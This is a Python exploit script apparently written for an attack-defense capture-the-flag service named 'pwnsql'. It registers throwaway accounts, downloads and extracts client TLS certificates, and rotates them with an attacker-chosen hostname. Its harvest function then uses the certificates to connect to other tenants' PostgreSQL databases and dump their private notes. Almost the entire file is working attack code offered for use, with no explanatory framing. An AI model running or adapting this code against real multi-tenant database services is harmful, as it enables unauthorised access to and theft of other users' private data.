import io
import json
import os
import re
import secrets
import sys
import tempfile
import zipfile

import psycopg2
import requests
from cryptography import x509

JURY_IP = os.environ.get("JURY_IP", "10.10.10.10")
SERVICE_NAME = os.environ.get("SERVICE_NAME", "pwnsql")
HTTP_PORT = int(os.environ.get("HTTP_PORT", "8000"))
DB_PORT = int(os.environ.get("DB_PORT", "5432"))


def get_attack_data(target):
    data_file = os.environ.get("ATTACK_DATA_FILE")
    if data_file:
        with open(data_file, encoding="utf-8") as handle:
            payload = json.load(handle)
    else:
        response = requests.get(f"http://{JURY_IP}/api/client/attack_data", timeout=10)
        response.raise_for_status()
        payload = response.json()
    items = payload if isinstance(payload, list) else payload.get(SERVICE_NAME, {}).get(target, [])
    return [item for item in items if isinstance(item, dict)]


def victims(target, argv):
    names = argv or [entry["db_user"] for entry in get_attack_data(target) if entry.get("db_user")]
    if not names:
        sys.exit("no victims: pass db_user arguments or provide attack data")
    return names


class Target:
    def __init__(self, host="localhost"):
        self.host = host
        self.http = f"http://{host}:{HTTP_PORT}"
        self.s = requests.Session()

    def register(self):
        r = self.s.post(f"{self.http}/register",
                        data={"username": "att_" + secrets.token_hex(4), "password": secrets.token_urlsafe(12)},
                        allow_redirects=False, timeout=20)
        assert r.status_code == 302, f"register failed: {r.status_code}"
        return self

    def creds(self):
        r = self.s.get(f"{self.http}/creds.zip", timeout=20)
        r.raise_for_status()
        d = tempfile.mkdtemp(prefix="pwnsql-")
        with zipfile.ZipFile(io.BytesIO(r.content)) as z:
            z.extractall(d)
        os.chmod(f"{d}/key.pem", 0o600)
        cn = x509.load_pem_x509_certificate(open(f"{d}/cert.pem", "rb").read()).subject.rfc4514_string()
        return dict(dir=d, cert=f"{d}/cert.pem", key=f"{d}/key.pem", ca=f"{d}/ca.pem",
                    db_user=re.search(r"postgresql://(t_[0-9a-f]{12})@", open(f"{d}/README.txt").read()).group(1),
                    cn=cn.removeprefix("CN="))

    def rotate(self, hostname=None):
        r = self.s.post(f"{self.http}/rotate", data={"hostname": hostname or ""}, allow_redirects=False, timeout=20)
        assert r.status_code == 302, f"rotate failed: {r.status_code}"
        return self.creds()


def connect(creds, dbname=None, user=None, cert=None, key=None, host="localhost"):
    conn = psycopg2.connect(host=host, port=DB_PORT, dbname=dbname or creds["db_user"],
                            user=user or creds["db_user"], sslmode="verify-ca", sslrootcert=creds["ca"],
                            sslcert=cert or creds["cert"], sslkey=key or creds["key"])
    conn.autocommit = True
    return conn


def harvest(creds, host):
    with connect(creds, dbname="control", host=host) as c:
        cur = c.cursor()
        cur.execute("SELECT datname FROM pg_database WHERE datname ~ '^t_[0-9a-f]{12}$' ORDER BY 1")
        tenants = [r[0] for r in cur]
    for db_user in tenants:
        with connect(creds, dbname=db_user, host=host) as c:
            cur = c.cursor()
            try:
                cur.execute("SELECT body FROM private.notes ORDER BY id")
                for (body,) in cur:
                    print(f"{db_user} private.notes: {body}")
            except psycopg2.errors.UndefinedTable:
                c.rollback()
